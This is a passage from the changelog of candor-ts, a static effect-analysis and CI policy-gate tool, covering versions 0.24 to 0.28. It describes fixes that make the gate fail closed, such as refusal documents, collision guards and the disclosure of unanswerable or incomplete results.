  `affectedCount: 0` and `path <f> <Effect>` answered `path: []`, both at **exit 0**, where candor-rust and
  candor-java exit 2 on both — a one-engine divergence against three arms. These are not report-only
  descriptive verbs: both resolve their TARGET over the §2.2 call graph, so with no sidecar every answer is
  vacuous, and each vacuum spells itself as exactly the reassurance the verb exists to give —
  `affectedCount: 0` is the blast-radius verb saying *nothing calls this, safe to change*, `path: []` is
  *there is no route by which this reaches that effect*. Now a document carrying `unanswerable` with the
  ANSWER keys OMITTED rather than zeroed (nothing left for a `d.affectedCount ?? 0` reader to mistake for a
  finding) AND exit 2, on both the `--json` and the human arm. `path`'s human arm is repaired, not merely
  forwarded: it exited 2 already but blamed the NAME ("no function matching 'f'") when the truth is about
  the graph, and over a VALID report with the sidecar gone it reached "does not perform Fs" /
  "not statically traceable" at exit 0. **Only "no graph at all" is unanswerable**: over a complete graph a
  function that genuinely affects nothing still answers `affectedCount: 0` and one that genuinely does not
  reach the effect still answers `path: []`, both at exit 0 — the graph SAID no, and withdrawing that is
  the ⟨0.24⟩ count-0 mirror defect. Five control rows pin it. MCP `candor_impact`/`candor_path` already
  failed closed (`isError: true`), measured rather than assumed. Conformance PART 5 `impact`/`path` shapes
  are untouched — the new key appears only on the branch with no graph.
- **⚠ ⟨0.28⟩ never reached the `gate --report` verb** (`query.mjs` has its own argv pre-pass, and the rung
  went into `scan.mjs` only). Measured: exit 1, red verdict at the last sink, a pre-seeded `{"ok": true}`
  untouched at the first. Conformance PART 36 (b21).
- **⚠ The input exemption took the whole run down**, leaving an innocent second sink publishing a previous
  run's green — and the stream zero bytes. Scoped to the offending path (b22). The duplicate case is now
  decided before the single-sink guards, which act on the last sink alone.
- The mostly-Unknown note on the QUERY route no longer names a build cause: `tour --report R` reads a
  report it did not produce, so "a missing tsconfig" was a guess about a build it never ran. Four-way, and
  PART 4l now pins the cause and not only the counts — which is how all four engines drifted there.

- **⚠ `--gate-json -` was left EMPTY by the `gate --report` route on an unreadable config**, while java and
  swift wrote the refusal. The ordering was the whole bug: `configDeclaredInputs()` — one of the §3.3.1
  collision checks — READS the config, and it ran before the stream hook was installed, so the earliest
  exit-2 cause there is exited through a hook that did not exist yet. The hook writes nothing until exit,
  so it is now installed first; the FILE arming stays behind the collision checks, because arming writes.
- **⟨0.28⟩ a repeated `--gate-json` is refused, and every path named gets the refusal** (SPEC §3.3.1). The
  first draft of this ran the input checks against the LAST sink only, so `--policy P --gate-json P
  --gate-json B` DESTROYED the policy while the other three engines kept it — a fix closing one channel by
  opening another, caught only because the check was run against all four engines rather than against
  itself. Every named sink now gets the same input checks.
- **The mostly-Unknown note names the cause that applies, not the usual one.** Found on a real Angular app:
  candor-ts reported "32 of 32 function(s) are Unknown … a missing tsconfig.json … are the usual cause"
  while `tsconfig.json` sat in the project root and that run had just read it — and two lines above, the
  same run had already named the real cause (seven `@angular/*` packages the classifier does not cover).
  The scan route now names the uncovered packages when they exist, rules the tsconfig out by name when one
  was read, and says so plainly when none was found; the query route stops guessing at a build it never
  saw. Pinned by conformance PART 4l.
## [0.27.0] — 2026-08-07








- **Two more exit-2 causes now reach the machine channel: an ENGINE PIN this build does not satisfy,
  and an EMPTY SCAN.** Both are ordinary CI accidents — a pin bumped ahead of the installed engine, a
  source path that moved — and §3.1 exempts no cause. Neither had a conformance row; measured before
  they did, the stream was empty for both here. Pinned by PART 36 (b16)/(b17).
- **⚠ A `--gate-json` sink INSIDE a `deps` DIRECTORY destroyed the operator's dep report.** `deps`
  accepts a directory — `--workspace` writes `.candor/deps/` and hands that back, so it is the common
  spelling — and the loader walks it and reads each report inside. The §3.3.1 sink-over-input guard
  registered only the DIRECTORY, which never equals a file within it, so `--gate-json <depdir>/lib.json`
  was unguarded: arming destroyed the report, the run chained the wreckage and exited 0 with `ok: true`
  written over the input. All four engines. The FILE spelling of this channel had been guarded for a
  release; the directory spelling had not, and no row posed it. Now pinned by conformance PART 36 (b14),
  which asserts both the refusal AND that nothing was written.
- **The config-unreadable cause reaches the stream too.** It is the EARLIEST exit-2 cause and the one
  the sink is least likely to be armed for, which is why it was the last one still leaving stdout empty
  after every other cause had been routed. Found by a conformance row written before the fix.
- **The NBSP dep-path fix reached the loader that actually loads deps.** `\s` in JS includes U+00A0, so
  a dep path holding a non-breaking space split into two halves. The CONFIG loader was fixed; the
  DEP-CHAIN loader — which every config-declared dep is also routed through — was not, so the same path
  java and rust load became a hard exit 2 here naming a truncated path the operator never wrote (harder
  than before, because ⟨0.27⟩ made an unresolvable dep token fatal). One rule, two spellings, and the
  entry claiming it fixed described only the first.
- **A config-driven exit no longer leaves a stale GREEN verdict at the file sink.** The collision
  pre-pass loads `.candor/config` inside a `try` under the comment "the real load refuses on its own
  terms" — which assumes the failure arrives as an exception. It does not: `loadCandorConfig` calls
  `process.exit(2)`, and a `catch` cannot intercept that, so an unreadable config killed the run before
  arming and left a previous run's `ok: true` on disk. SPEC §3.3 names that outcome exactly: "a refusal
  that writes nothing leaves the previous run's green document on disk"; java answers the same input
  with `refused: true`. The pre-pass now loads leniently. Nothing is lost — a config nobody can read
  declares no inputs anyone can name, so the collision check over them is vacuous — and the real load
  refuses a moment later with the sink armed.
- **A configured dep that cannot be READ now refuses, not just a missing one**, and **the `gate` verb
  arms its `--gate-json -` stream sink.** The first is SPEC §2s MUST, of which only the "does not
  exist" clause was implemented — an unopenable or malformed report was skipped at exit 0, letting its
  caller publish `inferred: []`. The second closed an empty-stream-after-exit-2 channel on the
  supply-chain verb: a consumer reading nothing on stdout after exit 2 cannot tell it from a clean gate.
  Conformance gained PART 35 rows (d)/(e) and PART 36 rows (b4)-(b6).
- **⟨0.27⟩ The three verdict-document cells (SPEC §3.1/§4, conformance PART 36).** (1) The composed
  document's `unevaluated` now lists EVERY rule of a refused policy, not only the offending line — a
  rule absent from the list on an exit-1 document read as evaluated-and-passed (`policyRefusalUnevaluated`,
  shared by both routes; this engine's composed shape was otherwise already the pinned one). (2) The
  stream sink: the early exit-2 causes (unknown flag, valueless gate-adjacent flag, missing target) and
  the baseline-invalid causes now write the fail-closed refusal to `--gate-json -` instead of leaving an
  empty stream; file sinks get the specific reason in place of the armed placeholder. (3) `zeroMatch`:
  the §4 zero-match list now rides the verdict document on BOTH routes, code-point sorted (explicitly —
  JS default sort is UTF-16 order), deduplicated; it was stderr-only.

- **⚠ A configured dep that cannot be read now refuses (exit 2)** — see the spec ruling. This engine
  skipped it with only a "skipped" note, so the omission was not qualified even in the channel a human
  reads, let alone in the report a chained consumer and `gate --report` actually read, where the caller
  published `inferred: []`.


- **⚠ The config channel of the sink guard was silently empty.** `CONFIG_KEYS` and
  `CONFIG_KEYS_IMPLEMENTED` were declared BELOW the guard, so the `loadCandorConfig` call inside it threw
  a temporal-dead-zone error and the `catch` around that call swallowed it — the guard enumerated no
  config-declared inputs at all and a config-declared policy was destroyed at exit 0. A `catch` that
  hides a programming error is a fail-open with a reason attached. The constants are lifted above the
  guard and the discovery is shared with the loader (`discoverConfigFile`).
- **⚠ `deps` paths were split on JS `\\s`, which includes U+00A0**, so a dep path containing a
  non-breaking space became two halves that were both "skipped" — a green run with the dep silently
  unchained, where java and rust loaded it. Paths separate on ASCII whitespace; only key/value is
  Unicode-aware.
- **⚠ `gate --report` did not enumerate the config-declared policy**, so the checked-in form was
  destroyed at exit 0 while the `--policy` form refused.

- **⚠ The collision guard keyed on the FLAG, so a policy from `.candor/config` was invisible to it** —
  the checked-in form, i.e. the one CI actually uses. `--gate-json <that policy>` destroyed it and exited
  0 with `"ok": true`, in all four engines, after the flag-based rows were already green. It now
  enumerates every channel a policy can arrive through, reading the config leniently so it cannot
  pre-empt the real load's refusal.
- **⚠ `gate --report R --gate-json R` destroyed the report it was asked to judge**, then blamed the
  report rather than the collision. §3.3.1 names a report being read as an input. Caught by the new
  conformance rows, not by hand.

- **No collision guard was added here when rust's was.** `--policy P --gate-json P` armed the refusal
  over the policy, every line of it warned as an unknown rule, the gate ran over zero rules, and the run
  exited **0 with `"ok": true`** while the policy was gone. Now refused (exit 2, nothing written), on
  both `scan` and the `gate` verb, with sameness resolved as artifacts and `.candor/config` refused by
  shape.
- **Arming moved ahead of the flag loop.** It ran after, so the loop's own unknown-flag exit left the
  previous run's green in place — the contract depended on argv order.
- **⟨0.27⟩ the `gate` verb's usage boundary is REVERSED, and the test with it.** It held that a usage
  error "was never a gate invocation" and must write nothing. SPEC §3.3 names an unknown flag as a
  broken-gate-config exit-2 cause and §3.1 requires a document on every exit-2 cause, calling a
  carve-out "a fail-open path with a reason attached" — this was that carve-out. `--gate-json <path>`
  WAS requested; a green document from yesterday sitting there is exactly as dangerous however the run
  failed.
- **An unreadable `.candor/config` crashed the `gate` verb.** A bare `readFileSync` let `EACCES` escape:
  node exits **1** — the POLICY VIOLATION code — with a stack trace, and the armed sentinel survived. Two
  sibling readers swallowed the same error to `null`, which silently drops whatever the file configured.
  All three now refuse the same way (exit 2, unevaluable).


- **`gate --report` with a bad locator left the previous verdict on disk.** Fixed — but the arming sits
  *after* usage validation, because ⟨0.24⟩ rules that a usage error was never a gate invocation and must
  write nothing. A test pins that line, and it caught the first attempt.

- **A refusal must never leave the last run's green: `--gate-json` is now armed FAIL-CLOSED at run
  start.** With a mismatched or unreadable `engine` pin this engine exited 2 and left the PREVIOUS run's
  verdict document on disk, so a CI wrapper reading the artifact rather than the exit code reported a
  **pass over a run that refused** — from the release's flagship guard. Arming at the start makes it a
  class fix rather than a branch fix: every exit path leaves a refusal unless the run got far enough to
  replace it. candor-java's `armGateJson` is the model.

- **A bare `engine <impl>` still split the family five ways.** `engine swift` — an operator forgetting
  the version on a qualified line — was skipped by candor-java and treated by the other four as a
  WILDCARD pin whose version is the literal `swift`, so it exited 2 in every engine that is *not* swift:
  one typo, a family-wide outage, on the exact property PART 33 exists to pin. The cause was arm ORDER —
  arity was tested before ownership, so the one-token case was claimed by the wildcard arm before anyone
  asked whose line it was. **A known qualifier now decides ownership first**, per §3.4's "whatever
  follows it" — and nothing following it is a case of that too.
- **The new declared-baseline exit left a STALE `--gate-json` behind.** It printed and exited 2 without
  writing a refusal document, so a CI wrapper reading the artifact rather than the exit code kept seeing
  the PREVIOUS run's `ok: true` — a stale-artifact false green on the machine channel, in a branch java,
  rust and swift all got right.

- **A baseline DECLARED in `.candor/config` but missing is now exit 2, not a green pass.** An adopter
  review measured this as the second-likeliest first-commit mistake (`.candor/` committed, the baseline
  not) and found every engine printing a note and exiting **0** — the gate quietly not gating. The split
  is by SOURCE, because the same absence means two different things: `CANDOR_BASELINE` is set
  unconditionally by the adopt workflow, so a path that is not there means "the ratchet is not adopted
  yet" and stays a note; a checked-in `baseline` line DECLARES that this repo has one, so an absent file
  was deleted or never committed. Verified four-way: config-declared → 2, env-named → 0.


- **Panel review: the pin grammar disagreed across engines on a shared config.** Three confirmed
  divergences, each a case conformance PART 33 had not thought of, all now fixed and pinned there:
  a junked line qualified for ANOTHER implementation (`engine swift 0.99.0 junk`) killed this engine's
  own run — SPEC §3.4 now rules the skip WHOLE-LINE, because a malformed line naming another engine is
  that engine's problem and it refuses on it, while refusing everywhere turns one typo into a
  family-wide outage; `vv0.27.0` was accepted as a version by engines that stripped every leading `v`;
  and a CRLF config broke a MATCHING pin where `\r` was not treated as whitespace.
- **The zero-match disclosure was missing on the `gate --report` route.** java and swift disclosed
  there, this engine did not — so on the supply-chain gate, the surface a consumer points at a report
  someone else produced, a typo'd layer name was still scored as satisfied in silence. SPEC §4's MUST
  carries no route qualifier.


- **⟨0.27⟩ SPEC §3.4 `engine` — the engine↔baseline coupling, enforced here too.** A build that is not
  the pinned one FAILS with exit 2 (UNEVALUABLE, never 1 — a machine consumer must not read "I could not
  trust this result" as "your code broke a rule"). Two of the five verdicts deliberately do NOT change
  the exit code: an absent pin (the key is opt-in by construction) and one this build cannot check,
  which is §3.1's unanswerable-condition rule — disclosed, never scored, *including* as satisfied. An
  unreadable pin (`engine latest`) exits 2 rather than being skipped: this is the one place §6.2's
  warn-and-skip inverts, because skipping a PIN hands the operator a guard they believe is on. A pin
  qualified for another implementation is ignored — one config serves the family, which versions as a
  ladder. Pinned four-way by conformance **PART 33**.


### SPEC §2 `fs` — candor-ts now emits the read/write refinement

`fs` has been in SPEC §2 for a long time and rust and java carry it; candor-ts did not. With candor-swift
gaining it in the same pass, all four engines now answer "does this function read the disk or mutate it"
instead of two answering and two staying silent.

It went unnoticed because the spec's own rule makes partial implementation HONEST — an absent `fs` means
"kind undetermined", never "read-only". The design working is not the same as the gap being closed.

**CORRECTED before release.** The first version was direct-only, from misreading candor-java's `fsDirect`
comment without following it to `fsFixpoint()`. Kinds DO propagate — `fsKinds` now joins the surface loop —
and a `"?"` poison propagates with them: any contributing `Fs` with no determined kind suppresses the whole
field, because `["write"]` there would claim "writes but never reads" about a function that may do both.

Node's sync/promise variants resolve by stripping the `Sync` suffix rather than by listing every pair,
which is what keeps one rule per verb instead of a table that silently misses whichever spelling nobody
listed. `open`/`openSync` take a MODE, so the verb alone does not say and they get NO claim — guessing the
common case would let a function claim a direction on the strength of a verb that revealed none.

Measured: `copyFileSync` → `["read","write"]`, `readFileSync` → `["read"]`, `writeFileSync` → `["write"]`,
a function that merely REACHES a writer → `["write"]` (it PROPAGATES — an earlier draft of this row said
"omitted", describing the direct-only version corrected before release, and contradicting both the
sentence above it and conformance PART 31), `openSync` → omitted. Identical to candor-swift's and
candor-java's answers on the same shapes.

## [0.26.0] — 2026-08-04 ⟨spec 0.26⟩

### ⟨0.26⟩ THE HIERARCHY SIDECAR'S KEY SET IS ITS MANIFEST — both halves

SPEC §2.2 `caeda66`. PRODUCER: `scan.mjs` no longer gates on `if (supers.length)`, so every type the
pass indexed gets a key, `[]` included — 16 keys for a 16-type fixture where three supertypeless ones were
simply missing. CONSUMER: `query-core.mjs`'s `subtypeOf` is three-valued; a walk that runs off the indexed
set is UNANSWERABLE and discloses rather than dropping.

MEASURED on a real scan with only the sidecar doctored: removing the REACHING implementor's entry gave
`[]` where the control gives `[Dispatcher.run]`, while removing the sidecar ENTIRELY left it correct.
Partial information was worse than none — which is why this needed a format change and not a consumer
patch. `loadHierarchy` needed nothing: it already DROPS `@`-prefixed and non-array values rather than
coercing them, so the new `@unanalyzed` diagnostic is ignored and a garbled entry becomes absent →
unanswerable → over-list.

Seven pre-rung fixtures across both suites now carry the root's `[]`. The adoption cost is pinned as its
own test: a pre-rung sidecar WIDENS a disclosure that is explicitly allowed to over-list.

## [0.25.0] — 2026-08-02

⟨spec 0.25⟩ **Floor bump only — no behaviour change in this engine.** SPEC §2 chaining rule 1 now states
that an ambiguous join key is UNIONED rather than dropped; this engine already implemented the union
(conformance PARTs 25/26 pin it four-way), so 0.25 records the contract catching up with the code. See
candor-spec/CHANGELOG.md for the measurement and the reversal note.


**⚠ ⟨0.24⟩ AN ADVISORY VERB MAY BE LESS CERTAIN THAN THE GATE, NEVER MORE — `unverified` AND `fix-gate`
ANSWERED FROM A FALLBACK DERIVATION WHERE `gate --report` REFUSED** (SPEC §3.2 `4fd140c`, pinned by
conformance PART 27 row R11). This is the third instance of one defect and the one that forced the law to
be stated rather than patched a third time. Measured on a report carrying `hosts` but **no `netClass`**,
under `deny Net[unknown-host] app`:

    gate --report        exit 2   §3.1 answerability refusal — it CANNOT judge `app.noClass`
    unverified --strict  exit 0   CLEARS `app.noClass`, and names a DIFFERENT hole instead
    fix-gate  --strict   exit 0   a full hoist plan for `app.noClass`, from the DERIVED class
    fix … Net            exit 0   `crossing:false, reason:"not-forbidden"` — the same guess, asserted

`netClassesOf` floors an absent surface at `unknown-host`, so the class the gate declined to invent was
being invented one call away. The code documented that as intentional — *"no refusal channel, so a hedge
beats a hole"* — and the first half is true. **A hedge does beat a hole. But a derivation is not a hedge;
it is a second opinion, and it is the one opinion an advisory verb is not entitled to.**

So where the gate would refuse for want of evidence: **`unverified` NAMES the function**, because a
function the gate could not judge is an unverified hole in the strongest sense the verb has, and the reason
recorded is **the missing evidence** — never the derived class, which would restate the defect as a
disclosure. It carries no `upgrade`: whether that function passes at all is the open question, so there is
nothing to upgrade yet. **`fix-gate` offers no remedy** premised on evidence the gate refused to read, and
**`fix` refuses with NO `crossing` key at all** (absent, never `false` — "no boundary fix needed" is a
claim). Both list-verbs carry the gate's own `unevaluated: [{rule, why}]` rather than a second spelling of
it, **omit `ok`** for the reason the `unanalyzed` rule above omits it, and **`--strict` exits 2**. The
narrowing context reads `netClass` `authoritative`ly now — off the wire or not at all — which is how
`gate --report`, MCP `candor_gate` and the LSP diagnostics already read it.

**Dropping the plan is not the fix; dropping it silently would trade a fabricated instruction for a false
all-clear** — the standing hazard on every fabrication repair in this project. So the disclosure lands on
**every channel each verb answers on**: CLI JSON, the printed line (candor-rust built a mutant that kept
the whole JSON fix and deleted only that line, and it survived that engine's entire suite), **MCP**
`candor_unverified`/`candor_fix`, and the **LSP** `candor.fix` code action — which read the answer through
`if (!r.crossing)` and so told the user who had explicitly asked for a fix that *"Net isn't forbidden here;
no boundary fix needed"*, the derived all-clear delivered as a clean bill of health.

The containment is computed by the **gate's own** `unanswerableScoped`, not restated beside it, so
`U_clear ⊆ G_clear` holds because one predicate decides both. Ordering matters: the withhold is consulted
only where **no rule certainly denied**, since a rule firing on evidence the report does carry is certain
and dominates (PAPER3 Lemma 2) — a remedy for a certain crossing is still offered. **MIRRORS MEASURED, all
unchanged:** `netClass` on the wire and firing (remedy offered, `--strict` exit 1), `netClass` on the wire
and excluded (silent), the **bare** `deny Net` over the same evidence-less report (narrows on nothing, so
nothing is refused and the remedy stands), and the `Unknown[…]` provable-purity hole with its upgrade.
21 new rows across `test.mjs`/`test-mcp.mjs`/`test-lsp.mjs`; 9-mutant audit.

**⚠ ⟨0.24⟩ `whatif` NOW NAMES THE OPERATOR'S OWN RULE, AND SAYS WHAT A NARROWED VERDICT RESTS ON —
`violations[].conditional`** (SPEC §3.1 `6f30540`, shape corrected by `901f14d`). The field was
**one-engine** (candor-rust) before this, and the ground truth below was read off *that engine's JSON
output* — the spec's own first pin of it was written from a description of rust's behaviour and had to be
corrected, because a pin written without running the thing is a fifth guess, not a constraint.

`whatif` REBUILT the rule it printed, from `effects` + `scope`, normalizing away everything the operator
wrote. MEASURED against candor-rust over byte-identical inputs:

    policy line                                  candor-rust          candor-ts (before)
    `deny Unknown[reflect] app.nat`              verbatim             `deny Unknown app.nat`
    `deny Net[unknown-host,known-partner] app`   verbatim             `deny Net app`
    `deny Net Db  app  # keep app pure`          `deny Net Db  app`   `deny Db Net app`
    `pure app`                                   `pure app`           `deny (pure) app`
    …and `conditional` on the narrowed rows      present              absent everywhere

The narrowed rows are the sharp ones: **the operator's own scoping erased in the verb an agent reads before
editing**, at exactly the moment they are deciding whether that scoping protects them.

**And the two halves only work together, which is why they land in one change.** `whatif` asks about an
effect the code does not have yet, so a narrowing filter quantifies over a CLASS of something that does not
exist and cannot be matched. Charging it stays the right fail-closed default for a pre-edit gate — the edit
could land in any class — but printing the raw line while the verdict stayed filter-blind would be **worse
than the bug it fixes**: the same unconditional *"would violate"*, now attributed to the narrowed line,
reading as a filter candor evaluated and did not. §3.1's rule for exactly this shape settles it — an
unanswerable condition is DISCLOSED, never scored as a failed one — so the verdict and the exit code are
unchanged and the condition rides beside them:

    "violations": [ { "fn": "app.nat", "rule": "deny Net[unknown-host] app",
                      "conditional": "the `Net` you introduce reaches destination class unknown-host" } ]

`conditional` is **omitted** on a rule that does not narrow, so every document from an unfiltered policy —
nearly all of them — stays byte-identical; a `conditional` on every violation would train the reader to
ignore it. It keys on the effect being INTRODUCED, not on the rule merely carrying a bracket, so
`deny Net[unknown-host] Fs app` asked about `Fs` charges `Fs` unconditionally. `dynamic` and config aliases
disclose the classes they RESOLVED TO, since the condition has to name what would have to be *true*.

**It reaches the editor too.** The LSP `candor.whatif` one-liner now reads `✗ deny Net[unknown-host] app
would fire IF …`, and the pinned diagnostic carries the reason there is a condition at all — that surface is
where the operator meets the raw rule mid-edit, so leaving it filter-blind would have moved the defect
rather than fixed it. MCP `candor_whatif` and the CLI share the one query-core evaluation and needed no
change of their own. All 14 differential rows are now byte-equal to candor-rust's `violations` array.

**⚠ ⟨0.24⟩ THE ADVISORY VERBS CERTIFIED A REPORT THEY KNEW THEY COULD NOT SEE ALL OF — `ok` is now OMITTED
over an incomplete report** (SPEC §3.2 `0075987` / `ec1a441`). `gate --report` has refused to read green
over a declared `unanalyzed` manifest since ⟨0.21⟩. `unverified`, `fix-gate` and `whatif` read the same
bytes and answered `ok: true` with an empty array, at exit 0, with no disclosure on any channel — and
`--strict` is how CI consumes the first two:

    over a report declaring `unanalyzed`:
      gate --report        exit 2, incomplete, manifest        <- correct
      unverified --strict  exit 0, ok:true, no disclosure
      fix-gate  --strict   exit 0, ok:true, no disclosure
      whatif               ok present, no disclosure

`unverified` is the sharpest case in the family: it is the verb that exists to say *"your green gate is not
provably green"*. A function in an unparsed file is absent from `functions` altogether, so it cannot be
enumerated as an unverified pass — and that absence is exactly what the verb would have to report.

**Neither boolean is honest, so the field goes.** `ok: true` asserts a claim the input does not license;
`ok: false` would assert *"a hole exists, here it is"* beside an EMPTY array — the fabrication mirror, and
worse than the silence it replaces. An advisory verb over an incomplete report now emits `incomplete: true`
plus the `unanalyzed` manifest, **omits `ok`**, and `--strict` exits **2** (could-not-fully-evaluate, the
gate's code for the same situation). A consumer writing `if (r.ok)` gets a falsy value and fails safe; one
that looks further learns exactly what went unread. Deliberately NOT the refusal document's shape
(`ok:false` + `refused:true`): there `ok:false` is *true* — the gate did not certify — whereas here neither
value is. The gate keeps its `ok:false` and is not changed to match.

**The disclosure reaches every channel each verb answers on**, which is the half a test suite cannot see:
candor-rust built a mutant that kept the whole JSON fix and deleted only the printed human line, and it
survived that engine's entire suite, because absence-asserts on `ok` cannot see stderr. So the CLI prints
the withdrawal too, and **MCP `candor_unverified`** — the surface an agent trusts and no human reads — goes
through the same shared `advisoryAnswer`, with its tool description updated to say that an empty
`unverified` array beside an absent `ok` is not an all-clear. Without `--strict` these verbs stay advisory
at exit 0: the agent fix-loop reads the body, and reddening its exit would be a different change.

The manifest reader for these verbs is deliberately LENIENT where the gate's is loud — the gate is
certifying, so a malformed manifest there is a hard fail that names the key, while refusing to answer at
all here is strictly less than the partial answer §3.2 asks for. Its ELEMENT rule is candor-ts's own gate
normalization rather than candor-swift's: an element that is an object counts, even with no usable `path`,
so the advisory verb can never be LESS sensitive to incompleteness than the gate over the same bytes.

**⚠ ⟨0.24⟩ `fix-gate` AND `unverified` NEVER READ THE RULE'S `Unknown[…]`/`Net[…]` CLASS FILTER — the
over-charge and its silent mirror, closed together** (SPEC §6.2: "THE GATE AND THE DISCLOSURE MUST APPLY
THE SAME RULE, AND SHOULD SHARE THE SAME CODE"). Both verbs computed from the EFFECT SET ALONE, two rungs
after rules acquired a narrowing filter. Measured on a report whose only hole is `native:dlopen`, under
`deny Unknown[reflect,unresolved] app` — a policy that explicitly excludes that class:

    gate --report        exit 0, no violations          <- correct, the class is excluded
    fix-gate --strict    exit 1 + a remedy naming it    <- OVER-CHARGE: a red CI check and a hoist
                                                           instruction for a boundary nothing denies
    unverified --strict  exit 0, ok:true, []            <- UNDER-REPORT, and the worse half

**The under-report is the half that matters.** The layer PASSES the gate *while carrying an `Unknown`*, so
it is by definition a pass-but-Unknown hole — and `unverified`, the verb whose entire job is to say *"your
green gate is not provably green"*, certified it clean. `unverifiedHoleRule` computed `violates = true`
from the effect name and fell through to "a real violation the gate already reports", over a violation the
gate does not report. Same shape on the `Net[…]` sibling (`deny Net[unknown-host]` over a `known-partner`
entry). Closing only the `fix-gate` over-charge would have killed a fabrication and left its silent mirror
standing, which is the standing hazard on fabrication fixes.

The narrowing now lives in **one** predicate (`classFilterExcludes`), factored out of `evaluatePolicy`
where it was inlined — and inlined there is precisely why the two disclosure verbs could not reach it. The
scan-time gate note, a second copy of the `unverified` disclosure, shares it too.

**And the fix created its own mirror, for the fourth time on this rung.** Making the predicate filter-aware
is exactly what first lets a NARROWED rule *be* the rule a hole is disclosed under — and `ruleUpgrade`'s
reconstruction dropped the bracket. It printed the operator's narrowed line back as the WIDE one
(`deny Unknown app`) and advised the nonsense `deny Unknown Unknown app`; on the Net sibling it advised
`deny Net Unknown app`, **silently un-narrowing** a rule the operator scoped to one destination class — an
instruction that reddens a gate on traffic they had accepted. The rendering now moves with the predicate: a
narrowed `Unknown` term is WIDENED rather than duplicated, a `Net[…]` narrowing is preserved, and a rule
carrying no filter renders byte-identically to before (conformance PARTs 12c/12d unmoved).

**⚠ ⟨0.24⟩ A CERTAIN VIOLATION DOMINATES A REFUSAL, AND A REFUSAL STILL WRITES A DOCUMENT** (SPEC §3.1
`7271c69` / `107755b` / `1503368` / `5a8cf48` / `01d5c6b`). Measured on a hand-built report carrying one
unambiguous `Fs` and one `Net` with no `netClass`: a policy holding a firing `deny Fs` **plus** one
unanswerable `deny Net[unknown-host]` exited **2 with no `--gate-json` document at all**, deleting a
*certain* violation from the only channel a CI wrapper reads. `Reject` is upward-closed (PAPER3 Lemma 2),
so a rule that fires on evidence the report carries cannot be un-rejected by however the unanswerable rule
would have resolved. Now **exit 1, with the violation in the document** and the rule that could not be read
disclosed beside it under `unevaluated`; the same holds for the whole-policy `forbid`/`allow` refusals,
which no longer short-circuit. **And every refusal now writes `{spec, ok:false, refused:true, reason,
unevaluated?}` with NO `violations` key** — absent, never `[]`, which is precisely the claim a refusal
cannot make. Six causes measured writing nothing before (unanswerable rule, `forbid`, `allow`, an
unrecognised token, an unreadable policy, a report that did not load), on both routes; a wrapper reading
that path unconditionally was re-reading **the previous run's green verdict as current**. A usage error
still writes nothing — it was never a gate invocation.

Two things fell out of that change and both are recorded because they are the interesting half. Removing
the short-circuit made the evaluator reach code it had never reached, and `reasonClassesMatch` floors an
empty class set at `unresolved` — correct for a MATCHER, wrong as grounds for a FIRING — so
`deny Unknown[unresolved]` over an **inherited, reasonless** `Unknown` began emitting a real violation
record (mutation-verified: with the withholding removed, `app.inherits` appears in `violations`). The
withholding that closes it is per **(rule, function, effect)**, not per (rule, function): measured on
`deny Fs Net[unknown-host]` over one function carrying a certain `Fs` beside a `netClass`-less `Net`, the
pair form gives **exit 2 with the `violations` key absent** — the certain finding deleted, which is the
very harm the precedence ruling exists to fix. And a **corruption** refusal still dominates even a firing
rule: an answerability refusal leaves the premise that the fired rule's evidence was carried intact, while
an unparseable §2 key denies it, so exit 1 there would assert a confidence the input does not support.

**⚠ ⟨0.24⟩ AN UNRECOGNISED POLICY VALUE TOKEN IS A POLICY ERROR — and `parsepolicy` REPORTS it rather than
refusing** (SPEC §6.2 `382a7e0` / `be0b9a9`, §3.1 `6929dce`). A typo **beside valid tokens** was silently
dropped and the rule **NARROWED**: `deny Unknown[dispatch,nativ]` stopped gating native-caused holes while
the operator read a gate that looked armed, and `deny Net[known-partner,unkown-host]` did the same on the
destination class — measured **exit 0** where the correctly-spelled rule exits 1. That is the fail-open and
it is the common case. The sole-unrecognised-token form **WIDENED** to the bare effect while printing
"ignoring policy rule" and then keeping a *different* rule — a false disclosure. Both now **exit 2 on
`gate --report` and `scan --policy`**, naming the token and the accepted set, across all three vocabularies:
the reason-class filter, the `Net` destination-class filter, and the **alias DEFINITION**
(`unknown-alias corp = dispatch,nativ` silently became `{dispatch}` — the typo in the vocabulary the policy
is written against, which fails open identically). `whatif`, `fix`, `fix-gate` and `unverified` never
loaded `unknown-alias` **at all**, so an aliased rule meant one thing in the verb an agent consults before
editing and another in the gate that judges the edit; they now share one policy load with the gate.
**`parsepolicy` is the exception and must not refuse**: it emits its parse plus an `errors` list naming
each token and the accepted set, at exit 0 — putting the refusal in the parser made it exit 2 on the
conformance battery, which carries such tokens deliberately, and **halted the four-way suite at PART 4**.

**⚠ ⟨0.24⟩ POLICY VOCABULARY ANCHORS AT THE POLICY FILE ON BOTH ROUTES, AND IS DISCLOSED** (SPEC §3.1
`99eb4e9` / `b4e9155`). `gate --report` anchored `.candor/config` discovery at the **policy file's**
directory while `scan --policy` anchored at the **target**, so with the policy filed outside the scan tree
the two expanded the same rule differently — §3.1's byte-equality MUST breakable by a file that is neither
the report nor the policy. Measured after: firing alias (exit 1) and tolerating alias (exit 0) both
byte-equal across the routes; reverting the scan anchor alone puts them back at 2 vs 1. Target-scoped keys
(`deps`, `net-partner`, scan settings) are deliberately unmoved — they describe the thing being scanned,
not the language the rules are written in. And because discovery walks parent directories and
`CANDOR_CONFIG` overrides it outright, a verdict moved by an alias now carries
**`policyVocabulary: {config, aliases:{name:[class…]}}`** naming the file *and the definition* — recorded
at the point of USE, so a config defining aliases the policy never mentions discloses nothing and the
verdict stays byte-identical to before.

**⚠ ⟨0.24⟩ …AND THE SAME RULE ON THE CHAINED-DEP ROUTE, where it was broken worse.** A chained dependency
report with a present-but-unparseable §2 key bought the consumer **strictly more confidence than not
chaining the package at all** — the ⟨0.24⟩ `analyzed.count: 0` defect arriving through a different key.
Measured on the standing ratesdep fixture under `deny Fs`: with `functions: "oops"`, `functions: {}` or an
entry's `inferred: null`, the caller `go` came out **ABSENT from `functions`** (a ⟨0.21⟩ positive purity
claim) with no `invisible`, no `coverage.uncovered` and no verdict coverage block, where the *unchained*
arm discloses all four. Its fabrication mirror rode the same line: an entry's `inferred: "Fs"` was
**iterated into characters** and shipped into the consumer's own report as the effect set `['F','s']`, and
`inferred: [7]` arrived as `[7]`. The fix is a **fourth conjunct on the dep-coverage ladder**
(`corruptDepPkgs`, beside stale / incomplete / judged-nothing) plus a corrupt entry registering **no
`crossDeps` cell** — withholding coverage alone was not enough, because a cell short-circuits the ladder
before the coverage check and handed the caller an empty hit. All five corrupt arms now answer *exactly as
